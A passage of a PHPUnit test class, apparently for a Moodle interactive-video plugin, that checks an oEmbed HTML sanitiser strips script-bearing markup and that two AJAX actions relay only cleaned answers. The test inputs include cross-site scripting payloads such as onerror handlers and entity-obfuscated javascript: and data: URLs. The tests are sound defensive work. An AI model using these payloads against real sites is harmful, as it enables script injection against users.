     * Change that must make it fail: leave a non-string html in the answer.
     *
     * @return void
     */
    public function test_an_html_member_that_is_not_a_string_is_dropped(): void {
        foreach (['["<img src=x onerror=alert(1)>"]', '{"a":"<img src=x onerror=alert(1)>"}', '1', 'null', 'true'] as $html) {
            $data = json_decode(oembed_html::clean_json_body('{"title":"T","html":' . $html . '}'), true);
            $this->assertArrayNotHasKey('html', $data, $html);
            $this->assertSame('T', $data['title'], $html);
            $data = json_decode(oembed_html::clean_response('{"title":"T","html":' . $html . '}'), true);
            $this->assertArrayNotHasKey('html', $data, $html);
        }
        // Control: a string html stays, cleaned.
        $data = json_decode(oembed_html::clean_json_body('{"html":"<iframe src=\\"https://a.example/\\"></iframe>"}'), true);
        $this->assertSame('<iframe src="https://a.example/" ' . self::POLICY . '></iframe>', $data['html']);
    }

    /**
     * A named HTML 5 character reference cannot rebuild a script scheme, whatever the serialiser does with it.
     *
     * @return void
     */
    public function test_named_references_cannot_rebuild_a_script_scheme(): void {
        $inputs = [
            '<a href="java&Tab;script:alert(1)">x</a>',
            '<a href="javascript&colon;alert(1)">x</a>',
            '<iframe src="java&NewLine;script:alert(1)"></iframe>',
            '<img src="javascript&colon;alert(1)">',
            '<a href="da&Tab;ta&colon;text/html,x">x</a>',
        ];
        foreach ($inputs as $input) {
            $clean = oembed_html::clean($input);
            $this->assertStringNotContainsString('javascript:', \core_text::strtolower($clean), $input);
            $this->assertDoesNotMatchRegularExpression('/&(Tab|colon|NewLine);/', $clean, $input);
            $this->assertStringNotContainsString('href=', $clean, $input);
            $this->assertStringNotContainsString('src=', $clean, $input);
        }
        $this->assertStringContainsString('href="https://example.com/?a=1&amp;b=2"', oembed_html::clean(
            '<a href="https://example.com/?a=1&b=2">x</a>'
        ), 'the control: an ordinary address stays');
    }

    /**
     * The decoded reading of an address is checked on its own, not only what the serialiser leaves.
     *
     * @return void
     */
    public function test_the_address_check_decodes_references_itself(): void {
        $method = new \ReflectionMethod(oembed_html::class, 'foreign_scheme');
        $this->assertTrue($method->invoke(null, 'href', 'java&Tab;script:alert(1)'));
        $this->assertTrue($method->invoke(null, 'src', 'data&colon;text/html,x'));
        $this->assertFalse($method->invoke(null, 'href', 'https&colon;//example.com/'));
        $this->assertFalse($method->invoke(null, 'href', '/relative?a=1&b=2'));
        $script = new \ReflectionMethod(oembed_html::class, 'runs_script');
        $this->assertTrue($script->invoke(null, 'href', 'java&NewLine;script&colon;alert(1)'));
        $this->assertFalse($script->invoke(null, 'href', 'https://example.com/'));
    }

    /**
     * The player's metadata lookup in ajax.php asks metadata_lookup which URL the caller may have, answers a refusal as a
     * failed lookup, and relays the answer through the JSON cleaner, cached or not.
     *
     * @return void
     */
    public function test_the_metadata_action_cleans_json_answers(): void {
        global $CFG;
        $source = file_get_contents($CFG->dirroot . '/mod/interactivevideo/ajax.php');
        $case = substr($source, strpos($source, "case 'get_from_url':"));
        $case = substr($case, 0, strpos($case, 'break;'));
        $this->assertStringContainsString(
            "\$answer = \\mod_interactivevideo\\local\\metadata_lookup::answer(\$context, \$url);\n"
                . "        if (\$answer === '') {\n"
                . "            throw new moodle_exception('invalidurl', 'error');\n"
                . "        }\n"
                . "        echo \\mod_interactivevideo\\local\\oembed_html::clean_json_body(\$answer);\n",
            $case
        );
        $this->assertSame(1, preg_match_all('/\becho\b/', $case), 'one answer, and it is the cleaned one');
        $this->assertStringNotContainsString('fetch_remote_metadata', $case, 'the lookup goes through the URL rule');
    }

    /**
     * The iframe content type's oEmbed action cleans what it relays.
     *
     * @return void
     */
    public function test_the_oembed_action_cleans_the_answer(): void {
        global $CFG;
        $source = file_get_contents($CFG->dirroot . '/mod/interactivevideo/plugins/iframe/ajax.php');
        $case = substr($source, strpos($source, "case 'getoembedinfo':"));
        $case = substr($case, 0, strpos($case, 'break;'));
        $this->assertMatchesRegularExpression('/echo\s+\\\\mod_interactivevideo\\\\local\\\\oembed_html::clean_response\(/', $case);
        $this->assertStringNotContainsString('echo \mod_interactivevideo\local\remote_fetcher::fetch(', $case);
    }
}
